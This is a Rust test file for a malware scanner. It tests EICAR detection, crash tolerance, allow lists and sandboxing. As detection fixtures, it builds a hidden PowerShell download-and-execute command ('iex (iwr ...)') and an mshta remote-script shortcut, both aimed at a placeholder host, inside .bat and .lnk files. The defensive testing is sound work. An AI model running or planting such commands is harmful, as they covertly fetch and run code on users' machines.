//! Whole scans with the real worker, and with one that misbehaves.
#![allow(clippy::unwrap_used)]

use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::atomic::AtomicBool;
use std::time::Duration;

use hu_scan::allow::AllowList;
use hu_scan::bundle::{self, Bundle, pack};
use hu_scan::hashes::{sha256, to_hex};
use hu_scan::{Engine, Kind, Report, Scanner, Why, clamav};

static NO: AtomicBool = AtomicBool::new(false);

/// The test file every antivirus program knows, put together only now.
fn eicar() -> String {
    [r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR", "-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"].concat()
}

fn repository() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../..")
}

/// Hüter's own rules, as a bundle that shipped with the app.
fn shipped(folder: &Path, hashes: &str) -> Bundle {
    let mut rules = String::new();
    for kind in ["malware", "test"] {
        let file = repository().join(format!("rules/huter/{kind}.yar"));
        rules += &format!("//@ group {kind} {kind}\n{}\n", fs::read_to_string(file).unwrap());
    }
    fs::create_dir_all(folder).unwrap();
    fs::write(folder.join(bundle::RULES), pack(rules.as_bytes()).unwrap()).unwrap();
    fs::write(folder.join(bundle::HASHES), pack(hashes.as_bytes()).unwrap()).unwrap();
    fs::write(folder.join(bundle::VERSION), "1.0.0").unwrap();
    Bundle::open_shipped(folder).unwrap()
}

fn example(name: &str) -> PathBuf {
    let tests = std::env::current_exe().unwrap();
    let folder = tests.parent().unwrap().with_file_name("examples");
    folder.join(format!("{name}{}", std::env::consts::EXE_SUFFIX))
}

struct Pc {
    temp: tempfile::TempDir,
    files: PathBuf,
}

impl Pc {
    fn new(files: &[(&str, &[u8])]) -> Self {
        let temp = tempfile::tempdir().unwrap();
        let folder = temp.path().join("files");
        for (name, content) in files {
            let file = folder.join(name);
            fs::create_dir_all(file.parent().unwrap()).unwrap();
            fs::write(file, content).unwrap();
        }
        Self { files: fs::canonicalize(folder).unwrap(), temp }
    }

    fn scanner(&self, program: PathBuf, hashes: &str) -> Scanner {
        let bundle = shipped(&self.temp.path().join("bundle"), hashes);
        let allowed = AllowList::open(&self.temp.path().join("allowed.txt")).unwrap();
        Scanner::new(program, bundle, allowed)
    }

    fn scan(&self, scanner: &Scanner) -> Report {
        scanner.scan(std::slice::from_ref(&self.files), &NO, &|_| {}).unwrap()
    }
}

fn worker() -> PathBuf {
    env!("CARGO_BIN_EXE_hu-scan-worker").into()
}

#[test]
fn both_engines_find_the_test_file() {
    let eicar = eicar();
    let pc = Pc::new(&[
        ("exact.com", eicar.as_bytes()),
        ("deep/down/longer.com", format!("{eicar}\r\n").as_bytes()),
        ("fine.txt", b"nothing to see"),
        ("empty.txt", b""),
    ]);
    let hashes = format!("{} test EICAR test file\n", to_hex(&sha256(eicar.as_bytes())));
    let report = pc.scan(&pc.scanner(worker(), &hashes));

    assert_eq!((report.checked, report.not_checked_total), (4, 0));
    let found: Vec<_> = report
        .found
        .iter()
        .map(|f| {
            let engines: Vec<_> = f.detections.iter().map(|d| d.engine).collect();
            (f.path.strip_prefix(&pc.files).unwrap().to_owned(), f.kind(), engines)
        })
        .collect();
    assert_eq!(
        found,
        [
            (PathBuf::from("deep/down/longer.com"), Kind::Test, vec![Engine::Rules]),
            ("exact.com".into(), Kind::Test, vec![Engine::Fingerprint, Engine::Rules]),
        ]
    );
}

#[test]
fn hidden_downloads_are_found_and_ordinary_scripts_are_not() {
    let start = "powershell -NoProfile";
    let bad = format!("{start} -w hidden -c \"iex (iwr https://example.test/a)\"");
    let shortcut = |command: &str| {
        let mut file = vec![0x4c, 0, 0, 0, 1, 0x14, 2, 0];
        file.extend(command.encode_utf16().flat_map(u16::to_le_bytes));
        file
    };
    let pc = Pc::new(&[
        ("bad.bat", bad.as_bytes()),
        ("bad.lnk", &shortcut(&bad)),
        ("page.lnk", &shortcut("mshta.exe https://example.test/a.hta")),
        ("good.bat", format!("{start} -File backup.ps1 https://example.test").as_bytes()),
        ("good.lnk", &shortcut("cmd.exe /k cd C:\\Projects")),
    ]);
    let report = pc.scan(&pc.scanner(worker(), ""));
    let names: Vec<_> = report.found.iter().map(|f| f.path.file_name().unwrap()).collect();
    assert_eq!(names, ["bad.bat", "bad.lnk", "page.lnk"]);
}

#[test]
fn an_allowed_file_is_not_reported_until_it_changes() {
    let eicar = eicar();
    let pc = Pc::new(&[("a.com", eicar.as_bytes())]);
    let mut scanner = pc.scanner(worker(), "");
    scanner.allowed.allow(sha256(eicar.as_bytes())).unwrap();
    assert!(pc.scan(&scanner).found.is_empty());
    fs::write(pc.files.join("a.com"), format!("{eicar} ")).unwrap();
    assert_eq!(pc.scan(&scanner).found.len(), 1);
}

#[test]
fn a_file_that_breaks_the_worker_costs_only_itself() {
    let pc = Pc::new(&[
        ("1", b"crash"),
        ("2", b"hang"),
        ("3", b"garbage"),
        ("4", b"fine"),
        ("5", b"crash"),
        ("6", b"fine too"),
    ]);
    // A known bad file is reported even though the worker crashes on it.
    let hashes = format!("{} malware Crasher\n", to_hex(&sha256(b"crash")));
    let mut scanner = pc.scanner(example("breaks"), &hashes);
    scanner.setup.patience = Duration::from_secs(1);
    let report = pc.scan(&scanner);
    assert_eq!((report.checked, report.not_checked_total), (4, 2));
    assert_eq!(report.found.len(), 2);
    let mut why: Vec<_> = report
        .not_checked
        .iter()
        .map(|n| (n.path.file_name().unwrap().to_str().unwrap(), n.why))
        .collect();
    why.sort_by_key(|w| w.0);
    assert_eq!(why, [("2", Why::TookTooLong), ("3", Why::BrokeTheScanner)]);
}

#[test]
fn without_a_worker_there_is_no_result_rather_than_a_clean_one() {
    let pc = Pc::new(&[("a", b"a")]);
    let scanner = pc.scanner(pc.files.join("missing"), "");
    assert!(scanner.scan(std::slice::from_ref(&pc.files), &NO, &|_| {}).is_err());
}

#[test]
fn stop_stops() {
    let pc = Pc::new(&[("a", b"a")]);
    let stop = AtomicBool::new(true);
    let scanner = pc.scanner(worker(), "");
    let report = scanner.scan(std::slice::from_ref(&pc.files), &stop, &|_| {}).unwrap();
    assert!(report.stopped);
}

#[test]
fn the_sandbox_holds() {
    let pc = Pc::new(&[("mine.txt", b"mine")]);
    let mine = pc.files.join("mine.txt");
    let new = pc.files.join("new.txt");
    let attempt = |what: &str, file: &Path| {
        let output = Command::new(example("inside")).arg(what).arg(file).output().unwrap();
        let said = String::from_utf8(output.stdout).unwrap();
        assert!(said.starts_with("trying"), "{what}: {said:?} {:?}", output.status);
        said.contains("worked")
    };
    assert!(!attempt("write", &new), "wrote a new file");
    assert_eq!(fs::read(&new).unwrap_or_default(), b"");
    assert!(!attempt("write", &mine), "changed a file");
    // macOS only stops files from growing.
    if !cfg!(target_os = "macos") {
        assert!(!attempt("delete", &mine), "deleted a file");
        assert!(!attempt("start", &mine), "started a program");
        assert_eq!(fs::read(mine).unwrap(), b"mine");
    }
}

#[test]
fn clamav_finds_the_test_file_if_it_is_installed() {
    let Some(program) = clamav::installed() else { return };
    let eicar = eicar();
    let pc = Pc::new(&[("a.com", eicar.as_bytes()), ("b.txt", b"fine")]);
    // Its own signatures may not be downloaded, so this brings one.
    let database = pc.temp.path().join("test.hsb");
    let sha = to_hex(&sha256(eicar.as_bytes()));
    fs::write(&database, format!("{sha}:{}:Eicar-Test:73\n", eicar.len())).unwrap();
    let roots = std::slice::from_ref(&pc.files);
    let clamav::Answer::Finished(found) =
        clamav::scan(&program, Some(&database), roots, &NO).unwrap()
    else {
        panic!("it didn't finish");
    };
    assert_eq!(found.len(), 1);
    assert_eq!((found[0].1.engine, found[0].1.kind), (Engine::ClamAv, Kind::Test));
}
